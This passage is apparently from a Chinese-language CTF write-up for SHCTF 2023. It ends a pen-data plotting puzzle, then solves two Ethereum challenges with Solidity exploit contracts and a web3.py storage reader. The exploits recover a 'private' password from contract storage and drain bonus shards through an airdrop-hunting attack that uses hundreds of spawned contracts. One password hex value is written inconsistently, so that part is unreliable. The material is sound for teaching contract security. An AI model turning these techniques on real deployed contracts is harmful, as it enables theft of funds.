                y = int("0x"+i.split()[2],16)
                # x = reverse(x)
                y = reverse(y)
                XY.append((x//10,y//10))

from PIL import Image

img = Image.new('RGB', (0x4000//10, 0x5000//10), 'white')

for x,y in XY:

    img.putpixel((x-1,y),(0,0,0))
    img.putpixel((x+1,y),(0,0,0))
    img.putpixel((x,y),(0,0,0))
    img.putpixel((x,y-1),(0,0,0))
    img.putpixel((x,y+1),(0,0,0))

img.transpose(Image.ROTATE_90).show()
```

![image-20231031195518458](./images/23.webp)

```
flag{miiii1_sm4rt_p3n_1s_So_Fun!}
```

用PIL画的，不如plt

可以看 [未定义师傅的题解](https://linmur.top/post/shctf-2023-misc-writeup/#strange-data)

## blockchain

### [WEEK2]blockchain signin

**32** **支队伍攻克**

> > 题目地址 （nc连接）101.37.81.166 10000
> >
> > RPC节点 101.37.81.166 10001
> >
> > 水龙头 101.37.81.166 10002
>
> 获取到的flag就是直接提交的格式，无需更改

题目源码

```
// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.9;

contract Greeter {
    string greeting;

    constructor(string memory _greeting) {
        greeting = _greeting;
    }

    function greet() public view returns (string memory) {
        return greeting;
    }

    function setGreeting(string memory _greeting) public {
        greeting = _greeting;
    }

    function isSolved() public view returns (bool) {
        string memory shctf = "welC0meToSHCTF2023";
        return keccak256(abi.encodePacked(shctf)) == keccak256(abi.encodePacked(greeting));
    }
}
```

入门的话看这个

<https://forum.butian.net/share/1953>

这篇挺详细的

关于solidity入门,可以刷这个

<https://cryptozombies.io/>

exp

```
// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.9;

contract Greeter {
    string greeting;

    constructor(string memory _greeting) {
        greeting = _greeting;
    }

    function greet() public view returns (string memory) {
        return greeting;
    }

    function setGreeting(string memory _greeting) public {
        greeting = _greeting;
    }

    function isSolved() public view returns (bool) {
        string memory shctf = "welC0meToSHCTF2023";
        return keccak256(abi.encodePacked(shctf)) == keccak256(abi.encodePacked(greeting));
    }
}

contract exp{
    //首先确定被攻击的合约地址，就是题目环境中使用步骤2生成的那个合约地址。
    address transcation=0x56f70E483F2657348a71ec8531e18330c08F7dEc;
    //将合约地址和被攻击合约的模板整合到一起
    Greeter target=Greeter(transcation);
    constructor()payable{}
    //自己定义一个攻击函数可供调用去攻击
    function hack() public returns(bool){
        bool ans=false;
        //根据被攻击合约地址的题目要求进行修改赋值
        string memory greeting="welC0meToSHCTF2023";
        target.setGreeting(greeting);
        //然后调用函数，检查是否满足事件要求
        ans=target.isSolved();
        return ans;
    }
}
```

### [WEEK3]贪玩蓝月

**2** **支队伍攻克**

> 贪玩蓝月，你没有玩过的全新版本，点一下，玩一年，装备只花一亿元，只需体验三分钟，你就会像我一样，爱上这款游戏。
>
> > 题目地址 （nc连接）101.37.81.166 20001
> >
> > RPC节点 101.37.81.166 20002
> >
> > 水龙头 101.37.81.166 20003
>
> 获取到的flag就是直接提交的格式，无需更改
>
> hint: <https://ctf-wiki.org/blockchain/ethereum/introduction>

题目源码

```
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.4.25;

contract greedyBlueMoon {
    mapping(address => uint) private shards;
    mapping(address => uint) private newcomer;
    uint private paralysisRing;
    address owner;
    uint80 private rates ;
    uint8 private bonus ;
    uint16 private price ;
    uint8 private loot;
    bytes10 private password;
    mapping(address => uint) private attackingType;
    mapping(address => uint) private waitTime;

    constructor(uint _bonus, uint _price, uint _rates, uint _loot, bytes10 _password) public {
        owner = msg.sender;
        bonus = uint8(_bonus);
        price = uint16(_price);
        rates = uint80(_rates);
        loot = uint8(_loot);
        password = _password;
    }

    function newcomerBundle() public {
        assert(newcomer[msg.sender] == 0);
        shards[msg.sender] += bonus;
        newcomer[msg.sender] = 1;
    }

    function buyShards() payable public {
        uint yourMoney = msg.value / rates;
        shards[msg.sender] += yourMoney;
    }

    function fightMob() public {
        waitTime[msg.sender] = now + 1 minutes;
        attackingType[msg.sender] = 1;
    }

    function collectingMobLoot() public {
        require((waitTime[msg.sender] < now),"Mob is alive");
        require(attackingType[msg.sender]==1);
        attackingType[msg.sender] = 0;
        shards[msg.sender] += 10;
    }

    function fightBoss() public {
        waitTime[msg.sender] = now + 52 weeks;
        attackingType[msg.sender] = 2;
    }

    function collectingBossLoot() public {
        require((waitTime[msg.sender] < now),"Boss is alive");
        require(attackingType[msg.sender]==2);
        attackingType[msg.sender] = 0;
        paralysisRing += 1;
    }

    function transfersOfItems(address to,uint value) public{
        assert(shards[msg.sender] >= value);
        shards[msg.sender] -= value;
        shards[to] += value;
    }

    function redeemingParalyzingRing(bytes10 _key) public {
        require((shards[msg.sender] >= price),"Please use the money power");
            require((keccak256(abi.encodePacked(password)) == keccak256(abi.encodePacked(_key))), "Wrong Password.");
        shards[msg.sender] -= price;
        paralysisRing +=1;
    }

    function isSolved() public view returns (bool) {
        require(paralysisRing >= 1);
        return true;
    }

}
```

79行, 不小心写多了

#### 思路

主要目的就是让`paralysisRing的值>=1`

而能做到这点的函数有两个

`redeemingParalyzingRing`(兑换麻痹戒指)和 `collectingBossLoot`(获取Boss掉落物)

`collectingBossLoot` 需要等待52周 而比赛时间只有一个月 明显不能用这个办法

那就去看`redeemingParalyzingRing`

而这个函数需要有超过`price`的碎片(shards) 和兑换口令 password

#### 获取password的值

> 考点: 读取private变量

但是 rates bonus price loot password 这些都是private的值

没有直接查看的接口

但是区块链上的所有数据都是公开的, private只是把数据标记为只允许合约内部修改

可以直接读取storage的slot来获取数据

```
# 插槽式数组存储
----------------------------------
|               0                |     # slot 0
----------------------------------
|               1                |     # slot 1
----------------------------------
|               2                |     # slot 2
----------------------------------
|              ...               |     # ...
----------------------------------
|              ...               |     # 每个插槽 32 字节
----------------------------------
|              ...               |     # ...
----------------------------------
|            2^256-1             |     # slot 2^256-1
----------------------------------
```

关于存储的知识 可以看这个

<https://ctf-wiki.org/blockchain/ethereum/storage>

由于区块链上所有操作都要花费gas, 对于最贵的永久存储的Storage型数据, 肯定是要紧密排列

所以我们来捋一下这些变量在slot的位置

```
    mapping(address => uint) private shards;            //slot0
    mapping(address => uint) private newcomer;          //slot1
    uint private paralysisRing;                         //slot2
    address owner;                                      //slot3
    uint80 private rates ;                              //slot3
    uint8 private bonus ;                               //slot3
    uint16 private price ;                              //slot4
    uint8 private loot;                                 //slot4
    bytes10 private password;                           //slot4
    mapping(address => uint) private attackingType;     //slot5
    mapping(address => uint) private waitTime;          //slot6
```

`mapping`的值不会存储在本slot 而是映射到`keccak256(k -> p)`的位置

但是会占据一整个slot

uint类型相当于`uint256` 也会占据一整个slot

一个slot有32字节的空间

`address`相当于 `uint160` 需要20字节的空间

`rates` 为`uint80` 需要10字节的空间

`bonus`占据一字节

但是剩下的空间存不开2字节的`price`了

所以会存到`slot4`

`loot`顺延

`password`也在slot4

还有一点 就是数据顺序是往高位存储(也就是靠右存储)

所以数据的结构是这样的

```
----------------------------------
|            shards              |     # slot 0
----------------------------------
|            newcomer            |     # slot 1
----------------------------------
|         paralysisRing          |     # slot 2
----------------------------------
|      bonus  rates  owner       |     # slot 3
----------------------------------
|      password  loot  price     |     # slot 4
----------------------------------
|         attackingType          |     # slot 5
----------------------------------
|           waitTime             |     # slot 6
```

使用web3.py读取的数据

```
0x0000000000000000000000000000000000000000000000000000000000000000
0x0000000000000000000000000000000000000000000000000000000000000000
0x0000000000000000000000000000000000000000000000000000000000000000
0x00420000066666666666666604d01a7455ef0251edf272e70b6872040df35b70
0x00000000000000000000000000000000000000007368637466326f32330a8f3a
```

对照上面分析的结果 来看就是

```
owner 	0x04d01a7455ef0251edf272e70b6872040df35b70
rates	0x00000666666666666666
bonus	0x42
price	0x8f3a
loot	0x0a
password 	0x007368637466326f32330
```

这里有一个我挖的小坑

你读到这里可能会以为`password`的值是`7368637466326f32330`

但是看定义变量可以发现是`bytes10 private password;`

所以前面还有个00也是password

所以完整的password的hex是 `007368637466326f32330`

读取数据的脚本

```
from web3 import Web3
w3 = Web3(Web3.HTTPProvider('http://101.37.81.166:20002'))

contract_address = '0xF61e1F2359dDE261bDfb3016a9a14aFED5604688'
for i in range(0,5):
    print(w3.eth.get_storage_at(contract_address,i).hex())
```

#### 获取足够的shards

> 考点: Airdrop Hunting(薅羊毛攻击)

现在可以知道 兑换麻痹戒指的价格是0x8f3a(36666)

而通过`buyShards`获取碎片的代价太过高昂

每个新账户可以调用一次`newcomerBundle` 获取0x42(66)的`shards`

`transfersOfItems`可以向指定账户转`shards`

> 36666÷66=555.54545454545454545454545454545

也就是说创建556个新账户然后向我转`shards`就可以

这里就是[薅羊毛攻击](https://ctf-wiki.org/blockchain/ethereum/attacks/airdrop-hunting/)

> 薅羊毛攻击指使用多个不同的新账户来调用空投函数获得空投币并转账至攻击者账户以达到财富累计的一种攻击方式。这类攻击方式较为普通且常见，只要是有空投函数的合约都能够进行薅羊毛。

虽然在**Gas limit**的过低的情况下,部署后要分别执行三次函数

次数稍微多了点(防止非预期) 不过也能接受

`未定义变量` 师傅用web3脚本进行交互的 等待时间太长

我直接用的solidity的new方法 创建合约然后向我的地址转`shards`

未定义变量 师傅的题解

<https://linmur.top/post/shctf-2023-blockchain-writeup/#%E8%B4%AA%E7%8E%A9%E8%93%9D%E6%9C%88>

我的exp

```
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.4.25;
import "SHCTF2023/greedyBlueMoon.sol";

contract attack{
    function attack_airdrop(int num) public {
        for(int i = 0; i < num; i++){
            new getShards(this);
        }
    }
    greedyBlueMoon target = greedyBlueMoon("目标合约地址");
    function buyRing()public {
        bytes10 key = 0x007368637466326f3233;
        target.redeemingParalyzingRing(key);
    }

    function testSolved() view public  {
        target.isSolved();
    }
}

contract getShards{
    constructor(address addr) public {
        greedyBlueMoon target = greedyBlueMoon("目标合约地址");
        target.newcomerBundle();
        target.transfersOfItems(addr,66);
    }
}
```

![image-20231031214515776](./images/24.webp)

部署后先执行三次`attack_airdrop`

再buyRing即可

![image-20231031214640205](./images/25.webp)
